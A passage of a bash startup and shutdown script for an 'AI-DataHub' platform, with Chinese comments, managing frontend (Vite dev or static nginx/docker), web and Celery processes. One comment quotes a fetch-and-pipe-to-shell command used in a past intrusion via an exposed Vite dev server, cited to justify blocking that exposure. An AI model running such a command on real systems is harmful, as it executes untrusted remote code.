    fi
    return 0
}

# static 模式总入口：先确保 dist 与源码一致（预构建包优先，按 FRONTEND_DIST_SOURCE 决定
# 是否允许回落编译），再按 FRONTEND_STATIC_SERVER 选实现。
# “禁止直接拿旧 dist 顶上”的不变式不变：产物必须来自命中指纹的包或本次构建。
start_frontend_static() {
    local pid_file="$1"
    local log_file="$2"

    ensure_frontend_dist || return 1
    log_info "前端产物来源: ${FRONTEND_DIST_LABEL}"

    case "$FRONTEND_STATIC_SERVER" in
        preview) start_frontend_preview "$pid_file" "$log_file" ;;
        docker)  start_frontend_docker  "$pid_file" "$log_file" ;;
        *)       start_frontend_nginx   "$pid_file" "$log_file" ;;
    esac
}

start_frontend() {
    local pid_file="$PID_DIR/frontend.pid"
    local log_file="$LOG_DIR/frontend.log"

    # 检查是否已运行
    if [ -f "$pid_file" ]; then
        local old_pid=$(cat "$pid_file")
        if kill -0 "$old_pid" 2>/dev/null; then
            # 端口/形态可能已改（FRONTEND_PORT / FRONTEND_MODE）：pid 存活但监听的不是目标端口，
            # 属于过期登记（旧 dev server 还留在旧端口上对外，这正是要消除的安全面）。
            local old_port=""
            old_port=$(ss -ltnp 2>/dev/null | grep "pid=${old_pid}," \
                | grep -oE ':[0-9]+[[:space:]]' | tr -d ':[:space:]' | head -1)
            if [ -n "$old_port" ] && [ "$old_port" != "$FRONTEND_PORT" ]; then
                log_warn "frontend 登记的 PID $old_pid 实际监听 $old_port（当前配置 $FRONTEND_PORT），按过期登记处理"
                rm -f "$pid_file"
            else
                log_warn "frontend 已在运行 (PID: $old_pid, 端口: $FRONTEND_PORT)"
                return 0
            fi
        else
            rm -f "$pid_file"
        fi
    fi

    # docker 静态服务器是常驻容器: pid 文件丢了但容器在跑时，不能报“端口被占用”就退出
    # （那会让人以为要手工清进程，实际只需重新纳管）
    if [ "$FRONTEND_MODE" = "static" ] && [ "$FRONTEND_STATIC_SERVER" = "docker" ] \
        && command -v docker >/dev/null 2>&1 \
        && docker container inspect -f '{{.State.Running}}' "$FRONTEND_DOCKER_CONTAINER" 2>/dev/null | grep -q true; then
        local running_pid
        running_pid=$(docker inspect -f '{{.State.Pid}}' "$FRONTEND_DOCKER_CONTAINER" 2>/dev/null)
        [ -n "$running_pid" ] && [ "$running_pid" != "0" ] && echo "$running_pid" > "$pid_file"
        log_warn "frontend 容器已在运行 ($FRONTEND_DOCKER_CONTAINER)，重新登记 PID 后跳过启动"
        return 0
    fi

    # 检查端口
    local occupied_pid=$(find_listen_pid "$FRONTEND_PORT")
    if [ -n "$occupied_pid" ]; then
        log_error "frontend 端口 $FRONTEND_PORT 已被进程 $occupied_pid 占用"
        return 1
    fi

    # 检查前端目录
    if [ ! -f "$FRONTEND_DIR/package.json" ]; then
        log_warn "前端目录不存在，跳过: $FRONTEND_DIR"
        return 1
    fi

    # static 模式（生产/服务器部署）：构建产物 + 静态托管，dev server 不参与
    if [ "$FRONTEND_MODE" = "static" ]; then
        log_info "启动 frontend (static, ${FRONTEND_HOST}:${FRONTEND_PORT}, 服务器: ${FRONTEND_STATIC_SERVER})"
        start_frontend_static "$pid_file" "$log_file"
        return $?
    fi

    # dev server 网络可达 = 已知 RCE 面，且已被实际利用（线上事故：攻击者经可达的
    # vite dev server 执行 `/bin/sh -c "curl .../vite1201.js | sh"`）。只告警不够——
    # 告警被忽略后就是一次入侵，所以默认直接拒绝；本机调试确需暴露时才显式 ACK。
    if [ "$FRONTEND_HOST" != "127.0.0.1" ] && [ "$FRONTEND_HOST" != "localhost" ]; then
        if [ "${ADH_ALLOW_DEV_EXPOSURE:-0}" != "1" ]; then
            log_error "拒绝以 dev 模式绑定 $FRONTEND_HOST：Vite dev server 对外可达即 RCE 面（源码直出 + 任意命令执行）"
            log_error "  服务器/生产部署：.env 改 FRONTEND_MODE=static（构建产物 + nginx/docker 托管），并关掉对外端口"
            log_error "  本机联调确需暴露：显式 ADH_ALLOW_DEV_EXPOSURE=1 再启动（自担风险，勿用于线上）"
            return 1
        fi
        log_warn "FRONTEND_MODE=dev + FRONTEND_HOST=$FRONTEND_HOST（已显式放行）：dev server 对网络暴露，等同于交出执行权"
    fi
    # 即使绑回环，被前置反向代理（nginx/云 LB）转发到公网也等价于对外暴露——
    # 线上事故形态就是 dev server 躲在反代后面被打。dev 只用于本机开发。
    log_warn "FRONTEND_MODE=dev 仅供本机开发：若本机对外提供前端服务（有前置反代/公网 IP），停止并用 FRONTEND_MODE=static"

    log_info "启动 frontend (dev, ${FRONTEND_HOST}:${FRONTEND_PORT})..."

    cd "$FRONTEND_DIR"
    # --port 以解析出的端口为准，--strictPort 保证被占时直接失败而不是静默换口
    # （否则下方会在错的端口上找进程，表现为“启动超时”而服务其实已在另一口跑着）
    # --host 缺省 127.0.0.1（frontend_port.sh 解析）：dev server 一旦网络可达就是攻击面
    # setsid：让 npm 自成会话/进程组，超时清理可整组终止，不留 vite 孤儿进程
    if command -v setsid >/dev/null 2>&1; then
        setsid nohup npm run dev -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort \
            >> "$log_file" 2>&1 < /dev/null &
    else
        nohup npm run dev -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort \
            >> "$log_file" 2>&1 < /dev/null &
    fi
    local npm_pid=$!

    # 等待监听：预算默认 60s——npm+vite 冷启动在高负载机器上可超过旧的 15s，
    # 旧口径把“晚一点就绪”误报成启动失败（服务其实已经起来了）。
    # 可用 FRONTEND_START_TIMEOUT 覆盖（如 120）。
    local wait_max="${FRONTEND_START_TIMEOUT:-60}"
    [[ "$wait_max" =~ ^[0-9]+$ ]] || wait_max=60
    local wait_count=0
    local vite_pid=""
    while [ "$wait_count" -lt "$wait_max" ]; do
        vite_pid=$(find_listen_pid "$FRONTEND_PORT")
        [ -n "$vite_pid" ] && break
        # npm 提前退出 = 真失败：立即报错并带日志尾巴，不空等满预算
        if ! kill -0 "$npm_pid" 2>/dev/null; then
            log_error "frontend 启动失败：npm 进程已退出 (日志: $log_file)"
            print_log_tail "$log_file"
            rm -f "$pid_file"
            return 1
        fi
        sleep 1
        wait_count=$((wait_count + 1))
    done

    # 预算耗尽前最后一次复查（可能刚好在边界绑上）
    [ -n "$vite_pid" ] || vite_pid=$(find_listen_pid "$FRONTEND_PORT")

    if [ -n "$vite_pid" ]; then
        echo "$vite_pid" > "$pid_file"
        log_info "frontend 启动成功 (PID: $vite_pid, 端口: $FRONTEND_PORT, 用时 ${wait_count}s)"
        return 0
    fi

    # 进程映射全部失效但服务实际在响应（工具/权限异常场景）：按已就绪登记，不误报失败
    if command -v curl >/dev/null 2>&1 \
        && curl -s -o /dev/null -m 3 "http://127.0.0.1:${FRONTEND_PORT}/"; then
        echo "$npm_pid" > "$pid_file"
        log_warn "frontend 已可访问但未能定位监听进程，暂以 npm PID 登记 (PID: $npm_pid)"
        return 0
    fi

    log_error "frontend 启动超时：${wait_max}s 内未监听端口 $FRONTEND_PORT (日志: $log_file)"
    print_log_tail "$log_file"
    if kill -0 "$npm_pid" 2>/dev/null; then
        # 清掉本次启动的整棵进程树：报失败却留 dev server 在跑是半态，会让下次启动误判
        kill -- -"$npm_pid" 2>/dev/null || kill "$npm_pid" 2>/dev/null
        sleep 1
        kill -9 -- -"$npm_pid" 2>/dev/null
        log_warn "已终止本次启动的前端进程 (组 PID: $npm_pid)；按上方日志修复后重跑 ./start-all.sh frontend -d"
    fi
    rm -f "$pid_file"
    return 1
}

# ═══════════════════════════════════════════════════════════════
# 函数: 停止前端
# ═══════════════════════════════════════════════════════════════
# static/nginx 会话的收尾：只按“本项目生成的配置文件”锚定 master，
# 不用裸 pkill nginx（系统 nginx 与本项目无关，误杀会打掉别的站点）。
# 也不按端口杀：端口上通常是 worker，杀掉会被 master 重启，显得“停不掉”。
cleanup_frontend_static() {
    local master=""
    if [ -s "$FRONTEND_NGINX_DIR/nginx.pid" ]; then
        master=$(cat "$FRONTEND_NGINX_DIR/nginx.pid" 2>/dev/null)
    fi
    if [ -n "$master" ] && kill -0 "$master" 2>/dev/null; then
        kill "$master" 2>/dev/null
    fi
    pkill -f "nginx: master process nginx -c ${FRONTEND_NGINX_CONF}" 2>/dev/null
    rm -f "$FRONTEND_NGINX_DIR/nginx.pid"
    return 0
}

# docker 形态的收尾：删除+核验统一在 frontend_port.sh 的 remove_frontend_container
# （容器名 → 监听端口反查 → 删后核验），本文件不再自己拼 docker rm。
# 不能只 kill 容器主进程：容器带了 --restart 策略，kill 完会被 docker 重新拉起。
cleanup_frontend_docker() {
    remove_frontend_container "$FRONTEND_PORT"
}

stop_frontend() {
    local name="frontend"
    local pid_file="$PID_DIR/${name}.pid"
    local docker_failed=0

    # static/nginx 先按配置收尾，避免只杀到 worker 导致 master 继续拉起；
    # static/docker 由 frontend_port.sh 统一收口（固定名字 → 监听端口反查 → 删后核验），
    # 删不掉时 docker_failed=1，绝不再打印“已停止”。
    cleanup_frontend_static
    cleanup_frontend_docker || docker_failed=1

    # 尝试从 PID 文件停止
    if [ -f "$pid_file" ]; then
        local pid=$(cat "$pid_file")
        if kill -0 "$pid" 2>/dev/null; then
            echo -e "  停止 ${name} (PID: $pid)..."
            kill "$pid" 2>/dev/null
            sleep 2
            if kill -0 "$pid" 2>/dev/null; then
                kill -9 "$pid" 2>/dev/null
            fi
        fi
        rm -f "$pid_file"
    else
        # PID 文件不存在时，通过端口查找进程
        local vite_pid=$(find_listen_pid "$FRONTEND_PORT")
        if [ -n "$vite_pid" ]; then
            echo -e "  停止 ${name} (PID: $vite_pid, 通过端口发现)..."
            kill "$vite_pid" 2>/dev/null
            sleep 2
            if kill -0 "$vite_pid" 2>/dev/null; then
                kill -9 "$vite_pid" 2>/dev/null
            fi
        fi
    fi

    # 终止后核验：容器没删掉、或端口仍被监听，都是“没停掉”（--restart 会把被杀的主进程拉回来）
    if [ "$docker_failed" = "1" ]; then
        echo -e "  ${RED}${name} 未能停止：前端容器删除失败（见上方告警）${NC}"
        return 1
    fi
    if lsof -i :"$FRONTEND_PORT" -sTCP:LISTEN -t >/dev/null 2>&1; then
        echo -e "  ${RED}${name} 未能停止：端口 ${FRONTEND_PORT} 仍被监听${NC}"
        return 1
    fi
    echo -e "  ${GREEN}${name} 已停止${NC}"
}

# ═══════════════════════════════════════════════════════════════
# 前台模式函数（日志带彩色服务名前缀，合并输出到控制台）
# ═══════════════════════════════════════════════════════════════

# 前台模式：记录真实监听进程 PID 供 stop-all.sh 精确停止
# （前台管道的 $! 是 awk 前缀进程而非服务本身，不登记会让 PID 文件过期）
write_fg_port_pid() {
    local name="$1" port="$2"
    local real_pid=""
    # 30 次预算：uvicorn/vite 冷启动（先 import 再 bind）在高负载机器上可超过旧的 10s
    for _ in {1..30}; do
        real_pid=$(find_listen_pid "$port")
        [ -n "$real_pid" ] && break
        sleep 1
    done
    if [ -n "$real_pid" ]; then
        echo "$real_pid" > "$PID_DIR/${name}.pid"
    else
        log_warn "${name} 未能解析监听进程，PID 文件未登记（stop-all.sh 将按端口兜底）"
    fi
}

fg_cleanup() {
    # 仅前台模式有子进程需要清理；后台(-d)模式退出也会命中本 EXIT trap，
    # 无前台子进程时静默退出，不打印误导性的“正在停止所有服务...”
    if [ -n "${FG_PIDS[*]}" ]; then
        echo ""
        log_info "正在停止所有服务..."
        for pid in "${FG_PIDS[@]}"; do
            if kill -0 "$pid" 2>/dev/null; then
                kill "$pid" 2>/dev/null
            fi
        done
        sleep 1
        for pid in "${FG_PIDS[@]}"; do
            if kill -0 "$pid" 2>/dev/null; then
                kill -9 "$pid" 2>/dev/null
            fi
        done
        log_info "所有服务已停止"
    fi
    exit 0
}

trap fg_cleanup SIGINT SIGTERM EXIT

# 前台模式启动单个 Python 服务
start_service_fg() {
    local name="$1"
    local module="$2"
    local port="$3"
    local color="$4"

    # 检查端口
    if lsof -i :"$port" -sTCP:LISTEN -t >/dev/null 2>&1; then
        log_error "${name} 端口 $port 已被占用"
        return 1
    fi

    log_info "启动 ${name} (端口: $port)"

    # 在子 shell 中启动，日志经 tee 落盘（前台模式也留现场）+ awk 加彩色前缀后输出到控制台
    (
        cd "$PROJECT_ROOT"
        PYTHONPATH="$PYTHONPATH" exec "$PYTHON" -m uvicorn "${module}:app" \
            --host 0.0.0.0 --port "$port" --log-level info 2>&1
    ) | tee -a "$LOG_DIR/${name}.log" | awk -v svc="$name" -v c="$color" -v n="\033[0m" \
        '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &

    local pid=$!
    FG_PIDS+=("$pid")

    sleep 1
    if ! kill -0 "$pid" 2>/dev/null; then
        log_error "${name} 启动失败"
        return 1
    fi

    write_fg_port_pid "$name" "$port"
}

# 前台模式启动 DataEngine
# 前台模式启动前端
start_frontend_fg() {
    local color="$1"

    if [ ! -f "$FRONTEND_DIR/package.json" ]; then
        log_warn "前端目录不存在，跳过"
        return 1
    fi

    local occupied_pid=$(find_listen_pid "$FRONTEND_PORT")
    if [ -n "$occupied_pid" ]; then
        log_error "frontend 端口 $FRONTEND_PORT 已被进程 $occupied_pid 占用"
        return 1
    fi

    log_info "启动 frontend (${FRONTEND_MODE}, ${FRONTEND_HOST}:${FRONTEND_PORT})"

    if [ "$FRONTEND_MODE" = "dev" ] \
        && [ "$FRONTEND_HOST" != "127.0.0.1" ] && [ "$FRONTEND_HOST" != "localhost" ]; then
        log_warn "FRONTEND_MODE=dev 且绑定 $FRONTEND_HOST：Vite dev server 已对网络暴露（源码直出 + 已知 RCE 面）"
        log_warn "  服务器部署请改 FRONTEND_MODE=static（构建产物 + 静态服务器）"
    fi

    # 前台 static：先确保产物（预构建包/编译），再前台跑静态服务器（nginx daemon off / preview）
    if [ "$FRONTEND_MODE" = "static" ]; then
        ensure_frontend_dist || return 1
        log_info "前端产物来源: ${FRONTEND_DIST_LABEL}"

        if [ "$FRONTEND_STATIC_SERVER" = "docker" ]; then
            log_error "FRONTEND_STATIC_SERVER=docker 是常驻容器，不支持前台模式（退出即删）"
            log_error "  请用后台模式：./start-all.sh -d（或 ./start-all.sh frontend -d）"
            return 1
        fi

        if [ "$FRONTEND_STATIC_SERVER" = "preview" ]; then
            log_warn "FRONTEND_STATIC_SERVER=preview：vite preview 仅供临时验证，不是生产服务器"
            (
                cd "$FRONTEND_DIR"
                exec npm run preview -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort 2>&1
            ) | tee -a "$LOG_DIR/frontend.log" | awk -v svc="frontend" -v c="$color" -v n="\033[0m" \
                '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &
            local ppid=$!
            FG_PIDS+=("$ppid")
            write_fg_port_pid "frontend" "$FRONTEND_PORT"
            return 0
        fi

        if ! command -v nginx >/dev/null 2>&1; then
            log_error "FRONTEND_MODE=static + FRONTEND_STATIC_SERVER=nginx，但本机没有 nginx"
            log_error "  安装 nginx，或临时用 FRONTEND_STATIC_SERVER=preview（非生产）"
            return 1
        fi
        if [ "$FRONTEND_PORT" -lt 1024 ] && [ "$(id -u)" -ne 0 ]; then
            log_error "端口 $FRONTEND_PORT < 1024 需 root 绑定；请改用高位端口 + 前置 nginx 反代"
            return 1
        fi
        write_frontend_nginx_conf || return 1
        if ! nginx -t -c "$FRONTEND_NGINX_CONF" -p "$FRONTEND_NGINX_DIR" >> "$LOG_DIR/frontend.log" 2>&1; then
            log_error "nginx 配置校验失败（见 $LOG_DIR/frontend.log）"
            return 1
        fi

        (
            exec nginx -c "$FRONTEND_NGINX_CONF" -p "$FRONTEND_NGINX_DIR" -g 'daemon off;' 2>&1
        ) | tee -a "$LOG_DIR/frontend.log" | awk -v svc="frontend" -v c="$color" -v n="\033[0m" \
            '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &
        local npid=$!
        FG_PIDS+=("$npid")

        # 登记 nginx master（按端口会拿到 worker：kill worker 会被 master 重启，显得停不掉）
        local master="" _i
        for _i in $(seq 1 20); do
            if [ -s "$FRONTEND_NGINX_DIR/nginx.pid" ]; then
                master=$(cat "$FRONTEND_NGINX_DIR/nginx.pid")
                if [ -n "$master" ] && kill -0 "$master" 2>/dev/null; then
                    break
                fi
            fi
            sleep 1
        done
        if [ -n "$master" ]; then
            echo "$master" > "$PID_DIR/frontend.pid"
        else
            log_warn "nginx master PID 未解析，stop-all.sh 将按端口兜底"
        fi
        return 0
    fi

    (
        cd "$FRONTEND_DIR"
        exec npm run dev -- --host "$FRONTEND_HOST" --port "$FRONTEND_PORT" --strictPort 2>&1
    ) | tee -a "$LOG_DIR/frontend.log" | awk -v svc="frontend" -v c="$color" -v n="\033[0m" \
        '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &

    local pid=$!
    FG_PIDS+=("$pid")

    write_fg_port_pid "frontend" "$FRONTEND_PORT"
}

# 前台模式启动 Celery worker / beat
start_celery_fg() {
    local name="$1"
    local color="$2"

    # 与后台模式一致兜底查重，防止前台重复启动叠加双实例
    local existing=$(find_celery_pids "$name" | tr '\n' ' ')
    if [ -n "$existing" ]; then
        log_warn "${name} 已有实例运行 (PID: ${existing}), 跳过启动"
        return 0
    fi

    log_info "启动 ${name}"

    build_celery_cmd "$name"
    (
        cd "$PROJECT_ROOT"
        PYTHONPATH="$PYTHONPATH" exec "${CELERY_CMD[@]}" 2>&1
    ) | tee -a "$LOG_DIR/${name}.log" | awk -v svc="$name" -v c="$color" -v n="\033[0m" \
        '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &

    FG_PIDS+=("$!")
}

# 前台模式启动 web 入口（单进程 :8000）
start_web_fg() {
    local color="$1"

    local ports=""
    while read -r port; do
        ports="$ports $port"
        if lsof -i :"$port" -sTCP:LISTEN -t >/dev/null 2>&1; then
            log_error "web 端口 $port 已被占用"
            return 1
        fi
    done < <(all_service_ports)

    log_info "启动 web (端口:${ports})"

    (
        cd "$PROJECT_ROOT"
        PYTHONPATH="$PYTHONPATH" exec "$PYTHON" -m backend.app.serve \
            --host 0.0.0.0 --log-level info 2>&1
    ) | tee -a "$LOG_DIR/web.log" | awk -v svc="web" -v c="$color" -v n="\033[0m" \
        '{printf "%s[%-12s]%s %s\n", c, svc, n, $0; fflush()}' &

    local pid=$!
    FG_PIDS+=("$pid")

    sleep 1
    if ! kill -0 "$pid" 2>/dev/null; then
        log_error "web 启动失败"
        return 1
    fi

    write_fg_port_pid "web" "$(all_service_ports | head -1)"
}

# 前台模式主流程
run_foreground() {
    FG_MODE=true

    echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
    echo -e "${BLUE}  AI-DataHub 数据中台 — 前台模式（Ctrl+C 停止）${NC}"
    echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
    echo ""

    local ci=0
    local success=0
    local fail=0

    # dataengine 已退役：执行载体由 semantics.execution 内嵌

    # ── 先编译、后运行（与后台模式同一口径）──────────────────────
    # 反例：先起 web/celery 再编译 → 编译峰值叠加在运行态内存之上，小机器没有余量可编。
    # 产物准备失败立即中止：不带着“无产物/旧产物”继续起服务（no-silent-degradation）。
    # 幂等：start_frontend_fg 的 static 分支会再调一次，命中指纹直接复用，不重编。
    if [ "$FRONTEND_MODE" = "static" ] && ! frontend_pid_alive; then
        log_info "预编译前端产物（早于 web/celery，避免运行态内存叠加）..."
        if ! ensure_frontend_dist; then
            log_error "前端产物准备失败，已中止启动（web/celery 未启动，不留半态）"
            # 前台模式挂着 EXIT trap（fg_cleanup 恒 exit 0），不摘掉会把失败退出码吞成 0
            trap - SIGINT SIGTERM EXIT
            exit 1
        fi
        log_info "前端产物就绪: ${FRONTEND_DIST_LABEL}"
    fi

    # 启动 web 入口（单进程 :8000，代替原 8 个微服务进程）
    # 返回码必须紧跟 if 判断：中间插 `((ci++))` 会把 $? 覆盖掉——ci 从 0 起时后置自增的
    # 表达式值为 0，bash 让 (( )) 返回 1，于是启动成功的 web 永远被记成「1 个失败」。
    # 计数一律用 $((...)) 赋值（不产生退出码），避免同类陷阱。
    if start_web_fg "${FG_COLORS[$ci]}"; then
        success=$((success + 1))
    else
        fail=$((fail + 1))
    fi
    ci=$((ci + 1))

    # 启动 Celery worker + beat（成败按各自返回码计，不得无条件记成功）
    for cname in "${CELERY_PROCS[@]}"; do
        if start_celery_fg "$cname" "${FG_COLORS[$((ci % ${#FG_COLORS[@]}))]}"; then
            success=$((success + 1))
        else
            fail=$((fail + 1))
        fi
        ci=$((ci + 1))
    done

    # 启动前端
    if start_frontend_fg "${FG_COLORS[$ci]}"; then
        success=$((success + 1))
    else
        fail=$((fail + 1))
    fi

    echo ""
    log_info "${success} 个服务已启动, ${fail} 个失败"
    echo ""
    local fe_host="$FRONTEND_HOST"
    [ "$fe_host" = "0.0.0.0" ] && fe_host="localhost"
    local fe_desc="$FRONTEND_MODE"
    [ "$FRONTEND_MODE" = "static" ] && fe_desc="static/${FRONTEND_STATIC_SERVER}"
    echo -e "  ${BLUE}前端:${NC}     http://${fe_host}:${FRONTEND_PORT}  (${fe_desc})"
    echo -e "  ${BLUE}Web API:${NC}    http://localhost:8000（web 单进程，全部模块）"
    echo ""
    echo -e "  ${YELLOW}按 Ctrl+C 停止所有服务${NC}"
    echo ""

    # 前台等待，任何子进程退出时继续等待其余进程
    wait
}

# ═══════════════════════════════════════════════════════════════
# 函数: 显示状态
# ═══════════════════════════════════════════════════════════════
show_status() {
    echo ""
    echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
    echo -e "${BLUE}  AI-DataHub 数据中台 — 服务状态${NC}"
    echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
    printf "  %-20s %-8s %-8s %-10s\n" "服务名" "端口" "PID" "状态"
    echo "  ─────────────────────────────────────────────────────"

    # dataengine 已退役，状态行不再展示

    # web 入口（单进程承载全部模块，监听口取注册表）
    local web_pid_file="$PID_DIR/web.pid"
    local web_status="未运行"
    local web_pid="-"
    if [ -f "$web_pid_file" ]; then
        web_pid=$(cat "$web_pid_file")
        if kill -0 "$web_pid" 2>/dev/null; then
            web_status="${GREEN}运行中${NC}"
        else
            web_status="${RED}已停止${NC}"
            web_pid="-"
        fi
    fi
    local web_ports=$(all_service_ports | paste -sd, -)
    printf "  %-20s %-16s %-8s " "web" "$web_ports" "$web_pid"
    echo -e "$web_status"

    # 前端状态
    local frontend_pid_file="$PID_DIR/frontend.pid"
    local frontend_status="未运行"
    local frontend_pid="-"
    if [ -f "$frontend_pid_file" ]; then
        frontend_pid=$(cat "$frontend_pid_file")
        if kill -0 "$frontend_pid" 2>/dev/null; then
            frontend_status="${GREEN}运行中${NC}"
        else
            frontend_status="${RED}已停止${NC}"
            frontend_pid="-"
        fi
    fi
    printf "  %-20s %-8s %-8s " "frontend:${FRONTEND_MODE}" "$FRONTEND_PORT" "$frontend_pid"
    echo -e "$frontend_status"

    # 产物来源（bundle/build + 指纹前 12 位）：排查“改了代码没生效”时第一眼看这里
    if [ "$FRONTEND_MODE" = "static" ] && [ -f "$FRONTEND_DIR/.dist-provenance" ]; then
        local prov_src prov_fp
        prov_src=$(sed -n 's/^source=//p' "$FRONTEND_DIR/.dist-provenance" | head -1)
        prov_fp=$(sed -n 's/^fingerprint=//p' "$FRONTEND_DIR/.dist-provenance" | head -1)
        echo -e "  前端产物: ${prov_src:-未知}(${prov_fp:0:12})"
    fi

    # Celery worker / beat 状态（无端口）
    # 前台模式不写 pid 文件（只靠 pid 判会误报"未运行"，而启动汇总又说"成功"——两套口径），
    # pid 文件缺失/失效时按 cmdline 兜底发现实例（与 start_celery_process 同一个判据）
    for cname in "${CELERY_PROCS[@]}"; do
        local c_pid_file="$PID_DIR/${cname}.pid"
        local c_status="未运行"
        local c_pid="-"
        if [ -f "$c_pid_file" ] && kill -0 "$(cat "$c_pid_file")" 2>/dev/null; then
            c_pid=$(cat "$c_pid_file"); c_status="${GREEN}运行中${NC}"
        else
            local live=$(find_celery_pids "$cname" | head -1)
            if [ -n "$live" ]; then
                c_pid="$live (按进程发现)"; c_status="${GREEN}运行中${NC}"
            elif [ -f "$c_pid_file" ]; then
                c_status="${RED}已停止${NC}"
            fi
        fi
        printf "  %-20s %-8s %-22s " "$cname" "-" "$c_pid"
        echo -e "$c_status"
    done

    echo ""
    echo -e "  日志目录: ${LOG_DIR}"
    echo -e "  PID目录:  ${PID_DIR}"
    echo ""
    local fe_host="$FRONTEND_HOST"
    [ "$fe_host" = "0.0.0.0" ] && fe_host="localhost"
    local fe_desc="$FRONTEND_MODE"
    [ "$FRONTEND_MODE" = "static" ] && fe_desc="static/${FRONTEND_STATIC_SERVER}"
    echo -e "  前端:     http://${fe_host}:${FRONTEND_PORT}  (${fe_desc})"
    echo -e "  Web API:  http://localhost:$(all_service_ports | head -1)"
    echo ""
}

# ═══════════════════════════════════════════════════════════════
# 主逻辑
# ═══════════════════════════════════════════════════════════════

# 加载环境变量
if [ -f "$PROJECT_ROOT/services/.env" ]; then
    set -a
    source "$PROJECT_ROOT/services/.env"
    set +a
fi

case "${1:-all}" in
    -d|--daemon)
        # 后台守护模式（原有的后台启动逻辑）
        trap - SIGINT SIGTERM EXIT  # 取消前台模式的 trap
        echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
        echo -e "${BLUE}  AI-DataHub 数据中台 — 后台模式启动${NC}"
        echo -e "${BLUE}═══════════════════════════════════════════════════════════${NC}"
        echo ""

        success=0
        fail=0

        # dataengine 已退役：执行载体由 semantics.execution 内嵌

        # ── 先编译、后运行 ────────────────────────────────────────
        # 顺序不能反：web/celery 起来后再编译，tsc+vite 的峰值（本仓实测需 2G+ 堆）
        # 叠加在运行态内存之上，小机器上会因没有余量把编译 OOM 掉，而服务已在跑，
        # 恢复只能整机重启。产物不在就不启动：宁可整体失败，也不带病上线。
        # 幂等：进入 static 分支时 ensure_frontend_dist 会再调一次，命中指纹直接复用，不重编。
        if [ "$FRONTEND_MODE" = "static" ] && ! frontend_pid_alive; then
            log_info "预编译前端产物（早于 web/celery，避免运行态内存叠加）..."
            if ! ensure_frontend_dist; then
                log_error "前端产物准备失败，已中止启动（web/celery 未启动，不留半态）"
                exit 1
            fi
            log_info "前端产物就绪: ${FRONTEND_DIST_LABEL}"
        fi

        # 启动 web 入口（单进程绑定注册表监听口，替代原 8 个微服务进程）
        if start_web; then
            ((success++))
        else
            ((fail++))
        fi

        # 启动 Celery worker + beat（依赖 dataflow 任务模块，排在微服务之后）
        if start_celery; then
            ((success+=2))
        else
            ((fail++))
        fi

        # 启动前端
        if start_frontend; then
            ((success++))
        else
            ((fail++))
        fi

        echo ""
        log_info "启动完成: ${success} 成功, ${fail} 失败"
        show_status
        # 有失败必须非零退出：否则调用方/CI 会把“1 失败”当成功
        [ "$fail" -eq 0 ] || exit 1
        ;;
    all)
        # 默认前台模式
        run_foreground
        ;;
    status)
        show_status
        ;;
    frontend)
        if [ "${2:-}" = "-d" ]; then
            trap - SIGINT SIGTERM EXIT  # 后台单服务模式与全量 -d 一致：取消前台清理 trap，否则 fg_cleanup 会把失败退出码吞成 0
            start_frontend
        else
            start_frontend_fg "${FG_COLORS[0]}"
            FG_MODE=true
            wait
        fi
        ;;
    celery)
        # 只启动 Celery worker + beat
        if [ "${2:-}" = "-d" ]; then
            trap - SIGINT SIGTERM EXIT  # 同 frontend -d：避免 fg_cleanup 吞掉失败退出码
            start_celery
        else
            start_celery_fg "celery-worker" "${FG_COLORS[0]}"
            start_celery_fg "dashboard-refresh-worker" "${FG_COLORS[1]}"
            start_celery_fg "celery-beat" "${FG_COLORS[2]}"
            FG_MODE=true
            wait
        fi
        ;;
    *)
        # 启动指定服务
        found=false
        for svc in "${SERVICES[@]}"; do
            IFS=':' read -r name module port <<< "$svc"
            if [ "$name" = "$1" ]; then
                if [ "${2:-}" = "-d" ]; then
                    trap - SIGINT SIGTERM EXIT  # 后台单服务模式与全量 -d 一致，取消前台清理 trap
                    start_service "$name" "$module" "$port"
                else
                    start_service_fg "$name" "$module" "$port" "${FG_COLORS[0]}"
                    FG_MODE=true
                    wait
                fi
                found=true
                break
            fi
        done
        if [ "$found" = false ] && [ "$1" != "frontend" ] && [ "$1" != "celery" ]; then
            log_error "未知服务: $1"
            echo "可用服务: ${SERVICES[*]} frontend celery"
            exit 1
        fi
        ;;
esac
